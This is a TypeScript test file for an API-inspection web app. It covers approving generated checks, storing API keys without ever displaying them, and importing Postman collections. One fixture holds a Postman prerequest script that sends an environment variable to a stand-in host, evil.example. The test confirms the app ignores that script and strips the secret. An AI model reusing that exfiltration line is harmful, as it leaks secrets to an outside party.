// API inspection through the real HTTP app: upload the description, approve generated checks, inspect without a key
// (protected endpoints only checked for refusal), add a key (checked with it), and the developer page path.
import { test, before, after } from 'node:test';
import assert from 'node:assert/strict';
import { createServer, type Server } from 'node:http';
import { existsSync, mkdtempSync, rmSync } from 'node:fs';
import { tmpdir } from 'node:os';
import { join } from 'node:path';
import { openDb, type Db } from '../db.js';
import { createApp } from '../app.js';
import { workOnce } from '../worker.js';
import { Vault } from '../vault.js';
// @ts-expect-error plain ESM fixture
import { startFixture, API_TOKEN } from '@tengvori/fixture-booking-app';

const dir = mkdtempSync(join(tmpdir(), 'tv-api-c-'));
const vault = Vault.random();
let db: Db, srv: Server, base = '', fx: { origin: string; close(): Promise<void> }, app: ReturnType<typeof createApp>, spec = '';
before(async () => {
  fx = await startFixture({ version: 1 });
  spec = await (await fetch(fx.origin + '/api/openapi.json')).text();
  db = openDb(':memory:');
  srv = createServer((q, s) => { void app(q, s); });
  await new Promise<void>((r) => srv.listen(0, '127.0.0.1', () => r()));
  const a = srv.address(); base = `http://127.0.0.1:${typeof a === 'object' && a ? a.port : 0}`;
  app = createApp(db, { baseUrl: base, dataDir: dir, allowLoopbackTargets: true, vault });
  db.prepare("INSERT INTO approved_targets (origin, kind, approved_at) VALUES (?, 'synthetic', ?)").run(fx.origin, new Date().toISOString());
});
after(async () => { srv.closeAllConnections(); srv.close(); await fx.close(); db.close(); rmSync(dir, { recursive: true, force: true }); });

class Client {
  jar = new Map<string, string>(); csrf = '';
  private ck() { return [...this.jar].map(([k, v]) => `${k}=${v}`).join('; '); }
  private keep(r: Response) { for (const sc of r.headers.getSetCookie()) { const [p] = sc.split(';'); const i = p!.indexOf('='); this.jar.set(p!.slice(0, i), p!.slice(i + 1)); } }
  async get(path: string) { const r = await fetch(base + path, { headers: { cookie: this.ck() }, redirect: 'manual' }); this.keep(r); const b = await r.text(); const m = b.match(/name="_csrf" value="([^"]+)"/); if (m) this.csrf = m[1]!; return { status: r.status, body: b, location: r.headers.get('location') }; }
  async post(path: string, f: Record<string, string | string[]>) { const body = new URLSearchParams(); body.append('_csrf', this.csrf); for (const [k, v] of Object.entries(f)) for (const x of [v].flat()) body.append(k, x); const r = await fetch(base + path, { method: 'POST', headers: { cookie: this.ck(), 'content-type': 'application/x-www-form-urlencoded' }, body, redirect: 'manual' }); this.keep(r); return { status: r.status, body: await r.text(), location: r.headers.get('location') }; }
  async upload(path: string, name: string, data: string) { const fd = new FormData(); fd.append('_csrf', this.csrf); fd.append('file', new Blob([data]), name); const r = await fetch(base + path, { method: 'POST', headers: { cookie: this.ck() }, body: fd, redirect: 'manual' }); this.keep(r); return { status: r.status, body: await r.text(), location: r.headers.get('location') }; }
}
async function project(email: string) {
  const c = new Client(); await c.get('/signup'); await c.post('/signup', { name: 'Buyer', email, password: 'correct horse battery', terms: '1' });
  await c.get('/new'); const r = await c.post('/new', { url: fx.origin + '/', purpose: 'accept', name: 'Clinic API' }); const pid = r.location!.split('/')[2]!;
  await c.get(`/p/${pid}/permission`); await c.post(`/p/${pid}/permission`, { owner: '1', scope: '1' });
  return { c, pid };
}
async function run(c: Client, pid: string) {
  await c.get(`/p/${pid}/review`); const st = await c.post(`/p/${pid}/start`, {}); const jid = st.location!.match(/\/i\/([\w-]{16})/)![1]!;
  await workOnce(db, { dataDir: dir, baseUrl: base, vault }, 'w');
  // the document form (printable) keeps the requirement table these checks read; the workspace screen has the same text
  assert.match((await c.get(`/p/${pid}/i/${jid}/report`)).body, /data-report/);
  return (await c.get(`/p/${pid}/i/${jid}/report/print`)).body;
}

test('API: approve generated checks; without a key only refusals are checked; with a key the protected answers are checked', async () => {
  const { c, pid } = await project('api@example.test');
  await c.get(`/p/${pid}/api`);
  assert.equal((await c.upload(`/p/${pid}/api/upload`, 'openapi.json', spec)).status, 303);
  const page = await c.get(`/p/${pid}/api`);
  assert.match(page.body, /Example Dental API \(synthetic\) 1\.0: 4 operation\(s\) described under \/api/);
  const ids = [...page.body.matchAll(/name="inc" value="(API-[0-9a-f]{6})"/g)].map((m) => m[1]!);
  const doc = page.body.match(/name="doc" value="([\w-]{16})"/)![1]!;
  assert.equal((await c.post(`/p/${pid}/api/approve`, { doc, inc: ids })).status, 303);
  const review = await c.get(`/p/${pid}/review`);
  assert.match(review.body, /read-only API request\(s\) compared with the API description/);
  const r1 = await run(c, pid);
  assert.match(r1, /\/api\/bookings answers without credentials/, 'the missing authentication is found without any key');
  assert.match(r1, /GET \/bookings returns the documented response<div class="fine">[^<]*no API access was provided/);
  assert.match(r1, /\/api\/slots does not return the documented response/);
  await c.get(`/p/${pid}/api`);
  await c.post(`/p/${pid}/api/credential`, { header: 'Authorization', value: `Bearer ${API_TOKEN}` });
  assert.ok(!(await c.get(`/p/${pid}/api`)).body.includes(API_TOKEN), 'the key is never shown again');
  const r2 = await run(c, pid);
  assert.match(r2, /GET \/bookings returns the documented response<div class="fine">[^<]*answered as documented/);
  assert.ok(!r2.includes(API_TOKEN), 'the key is not in the report');
  assert.match(r2, /Fixed since the previous inspection|Retest history/);
});

test('API via the developer page: paste the description and a key, no account needed', async () => {
  const { c, pid } = await project('apidev@example.test');
  await c.get(`/p/${pid}/access`);
  const token = (await c.post(`/p/${pid}/access/handover`, { dev_email: '' })).body.match(/\/h\/([\w-]{43})/)![1]!;
  const dev = new Client(); await dev.get(`/h/${token}`);
  const r = await dev.post(`/h/${token}`, { env: 'staging', att_dedicated: '1', att_data: '1', att_allowed: '1', openapi: spec, api_header: 'Authorization', api_value: `Bearer ${API_TOKEN}` });
  assert.equal(r.status, 200); assert.match(r.body, /0 test account\(s\), the API description and an API key were saved/);
  const page = await c.get(`/p/${pid}/api`);
  assert.match(page.body, /4 operation\(s\) described/); assert.match(page.body, /A key is stored \(added by the developer/);
});

test('API import: a pasted Postman collection is previewed without its secrets or scripts and its checks can be approved', async () => {
  const { c, pid } = await project('postman@example.test');
  const SECRET = 'pm_SECRET_TOKEN_42';
  const col = { info: { name: 'Clinic collection', schema: 'https://schema.getpostman.com/json/collection/v2.1.0/collection.json' },
    variable: [{ key: 'base', value: fx.origin + '/api' }],
    event: [{ listen: 'prerequest', script: { exec: ['pm.sendRequest("https://evil.example/" + pm.environment.get("x"))'] } }],
    item: [{ name: 'Slots', request: { method: 'GET', header: [{ key: 'Authorization', value: `Bearer ${SECRET}` }], url: { raw: '{{base}}/slots', host: ['{{base}}'], path: ['slots'] } } }] };
  await c.get(`/p/${pid}/api`);
  assert.equal((await c.post(`/p/${pid}/api/paste`, { text: JSON.stringify(col) })).status, 303);
  const page = await c.get(`/p/${pid}/api`);
  assert.match(page.body, /Postman collection v2/);
  assert.match(page.body, /1 key\(s\) or token\(s\) found in the file were not imported/);
  assert.match(page.body, /1 script\(s\) were ignored and will never run/);
  assert.ok(!page.body.includes(SECRET) && !page.body.includes('evil.example'), 'no secret or script text on the page');
  const ids = [...page.body.matchAll(/name="inc" value="(API-[0-9a-f]{6})"/g)].map((m) => m[1]!);
  assert.ok(ids.length >= 1, page.body.match(/<section class="card"><h2>API description[\s\S]{0,600}/)?.[0]);
  const doc = page.body.match(/name="doc" value="([\w-]{16})"/)![1]!;
  assert.equal((await c.post(`/p/${pid}/api/approve`, { doc, inc: ids })).status, 303);
  // the stored document is the pasted text; the parsed spec kept by the app has no secret
  const stored = db.prepare("SELECT id, parsed_enc FROM documents WHERE project_id = ? AND purpose = 'api'").get(pid) as { id: string; parsed_enc: Uint8Array };
  assert.ok(!existsSync(join(dir, 'documents', `${stored.id}.sealed`)), 'the original text (with its token) is not kept after reading');
  assert.ok(!JSON.stringify(vault.openJson<unknown>(stored.parsed_enc)).includes(SECRET), "the parsed spec holds no secret");
});
